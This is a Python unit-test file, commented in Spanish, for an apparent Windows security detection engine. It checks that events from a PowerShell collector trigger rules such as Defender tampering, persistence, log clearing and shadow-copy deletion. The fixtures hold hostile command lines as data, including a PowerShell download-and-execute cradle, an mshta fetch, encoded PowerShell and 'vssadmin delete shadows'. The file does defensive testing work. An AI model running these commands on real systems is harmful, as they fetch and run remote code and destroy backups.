# SPDX-License-Identifier: Apache-2.0
"""Contrato colector PowerShell ↔ motor de detección.

El colector `collectors/windows_collect.ps1` emite eventos JSONL con un esquema
exacto. Estas pruebas fijan ese contrato: si cambia el nombre de un campo en el
colector o en `detection.py`, la regla deja de dispararse y esta prueba lo caza.
Cada evento está escrito EXACTAMENTE como lo produce el colector (mismos `kind`
y claves de `details`)."""
import unittest

from vigia_soc.model import normalize
from vigia_soc.detection import detect


def _reglas(evento_crudo):
    return {a['rule_id'] for a in detect([normalize(evento_crudo)])}


BASE = {'timestamp': '2026-12-25T12:00:00Z', 'source': 'windows', 'host': 'PC-01'}


class ContratoEstadoEnVivo(unittest.TestCase):
    """Los kind que hasta ahora no tenían colector en vivo en Windows."""

    def test_defender_apagado_dispara_R24(self):
        ev = {**BASE, 'kind': 'defense_status',
              'details': {'desactivado': True,
                          'que': 'Protección en tiempo real de Microsoft Defender'}}
        self.assertIn('R24', _reglas(ev))

    def test_exclusion_defender_dispara_R27(self):
        ev = {**BASE, 'kind': 'av_exclusion',
              'details': {'tipo': 'ruta', 'ruta': r'C:\Users\Public'}}
        self.assertIn('R27', _reglas(ev))

    def test_wmi_persistence_dispara_R28(self):
        ev = {**BASE, 'kind': 'wmi_persistence',
              'details': {'nombre': 'EvilConsumer',
                          'comando': 'powershell -nop -enc ZQBj'}}
        self.assertIn('R28', _reglas(ev))

    def test_autorun_sospechoso_dispara_R26(self):
        ev = {**BASE, 'kind': 'autorun',
              'details': {'sospechoso': True, 'nombre': 'Updater',
                          'comando': r'mshta http://x.invalid/a.hta',
                          'ubicacion': r'HKCU\...\Run'}}
        self.assertIn('R26', _reglas(ev))

    def test_autorun_benigno_no_dispara(self):
        ev = {**BASE, 'kind': 'autorun',
              'details': {'sospechoso': False, 'nombre': 'OneDrive',
                          'comando': r'C:\Program Files\OneDrive.exe', 'ubicacion': r'HKCU\...\Run'}}
        self.assertNotIn('R26', _reglas(ev))

    def test_defender_detecta_amenaza_dispara_R31(self):
        # Defender/Windows Defender Operational, EventID 1116/1117.
        ev = {**BASE, 'kind': 'threat_detected',
              'details': {'defender_event_id': 1117, 'amenaza': 'Trojan:Win32/Wacatac.B!ml',
                          'ruta': r'C:\Users\casa\Downloads\crack.exe',
                          'accion': 'Cuarentena', 'severidad': 'Grave'}}
        self.assertIn('R31', _reglas(ev))


class ContratoProcesoSysmon(unittest.TestCase):
    """process_start desde Sysmon EID 1 (o 4688), con el mismo esquema."""

    def test_descarga_en_memoria_dispara_R21(self):
        ev = {**BASE, 'kind': 'process_start', 'process': r'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe',
              'parent_process': r'C:\Windows\explorer.exe',
              'details': {'cmdline': 'powershell IEX (New-Object Net.WebClient).DownloadString("http://x")',
                          'encoded_command': False}}
        self.assertIn('R21', _reglas(ev))

    def test_vssadmin_dispara_R30(self):
        ev = {**BASE, 'kind': 'process_start', 'process': r'C:\Windows\System32\vssadmin.exe',
              'parent_process': r'C:\Windows\System32\cmd.exe',
              'details': {'cmdline': 'vssadmin.exe delete shadows /all /quiet', 'encoded_command': False}}
        self.assertIn('R30', _reglas(ev))

    def test_comando_codificado_dispara_R03(self):
        ev = {**BASE, 'kind': 'process_start', 'process': 'powershell.exe',
              'parent_process': r'C:\Program Files\Microsoft Office\winword.exe',
              'details': {'cmdline': 'powershell -enc ZQBjAGgAbwA=', 'encoded_command': True}}
        self.assertIn('R03', _reglas(ev))


class ContratoRegistroEventos(unittest.TestCase):
    def test_scriptblock_4104_dispara_R22(self):
        ev = {**BASE, 'kind': 'powershell_script', 'process': 'powershell.exe',
              'details': {'ps_event': 4104,
                          'texto': '[Reflection.Assembly]::Load($b); (New-Object Net.WebClient).DownloadString($u)'}}
        self.assertIn('R22', _reglas(ev))

    def test_servicio_7045_dispara_R20(self):
        ev = {**BASE, 'kind': 'persistence',
              'details': {'nuevo': True, 'tipo': 'servicio', 'nombre': 'EvilSvc',
                          'comando': r'C:\Users\Public\svc.exe'}}
        self.assertIn('R20', _reglas(ev))

    def test_cuenta_creada_4720_dispara_R23(self):
        ev = {**BASE, 'kind': 'account_change', 'user': 'intruso',
              'details': {'windows_event_id': 4720, 'accion': 'usuario_creado'}}
        self.assertIn('R23', _reglas(ev))

    def test_log_borrado_1102_dispara_R25(self):
        ev = {**BASE, 'kind': 'log_cleared', 'details': {'windows_event_id': 1102, 'registro': 'Security'}}
        self.assertIn('R25', _reglas(ev))


if __name__ == '__main__':
    unittest.main()
